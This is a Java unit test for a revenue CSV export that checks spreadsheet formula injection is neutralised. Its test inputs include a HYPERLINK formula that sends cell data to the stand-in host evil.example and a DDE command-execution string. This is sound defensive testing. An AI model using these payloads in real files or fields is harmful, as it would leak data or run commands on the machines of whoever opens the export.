package com.buyology.ecommerce.revenue.service;

import org.junit.jupiter.api.Test;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.ValueSource;
import org.springframework.test.util.ReflectionTestUtils;

import static org.assertj.core.api.Assertions.assertThat;
import static org.mockito.Mockito.CALLS_REAL_METHODS;
import static org.mockito.Mockito.mock;

/**
 * A supplier chooses their business name, and an admin opens the export. Cells that a spreadsheet
 * would run as a formula are neutralised; everything else must come out exactly as before.
 */
class RevenueExportCsvTest {

    private final RevenueExportService service = mock(RevenueExportService.class, CALLS_REAL_METHODS);

    private String cell(String value) {
        return ReflectionTestUtils.invokeMethod(service, "csvCell", value);
    }

    @ParameterizedTest
    @ValueSource(strings = {
            "=HYPERLINK(\"https://evil.example/?\"&A1,\"Open\")",
            "+1+1", "-1+1", "@SUM(A1:A9)", "=1+1", "-cmd|' /C calc'!A0", "\tTabbed", "\rReturned", "\nNewline", "-",
            "-5.00 net", "+971501234567x"
    })
    void aCellThatCouldRunIsMarkedAsText(String value) {
        String written = cell(value);
        assertThat(written).as(value).matches("(?s)\"?'.*");
    }

    @Test
    void quotingStillWrapsANeutralisedCell() {
        assertThat(cell("=SUM(A1,B1)")).isEqualTo("\"'=SUM(A1,B1)\"");
    }

    @ParameterizedTest
    @ValueSource(strings = {"-125.50", "-1", "0", "42", "1250.00", "0.00", "-0.01", "-1E+3", "1E+3"})
    void aNumberStaysANumber(String value) {
        assertThat(cell(value)).isEqualTo(value);
    }

    @ParameterizedTest
    @ValueSource(strings = {"Acme Trading LLC", "TOTAL", "2026-11", "Supplier", "Net Revenue", "A=B", "3+4", ""})
    void ordinaryTextIsUntouched(String value) {
        assertThat(cell(value)).isEqualTo(value);
    }

    @Test
    void aMissingValueIsAnEmptyCell() {
        assertThat(cell(null)).isEmpty();
    }

    @Test
    void ordinaryQuotingIsUnchanged() {
        assertThat(cell("Acme, Inc")).isEqualTo("\"Acme, Inc\"");
        assertThat(cell("The \"Best\" Shop")).isEqualTo("\"The \"\"Best\"\" Shop\"");
    }
}
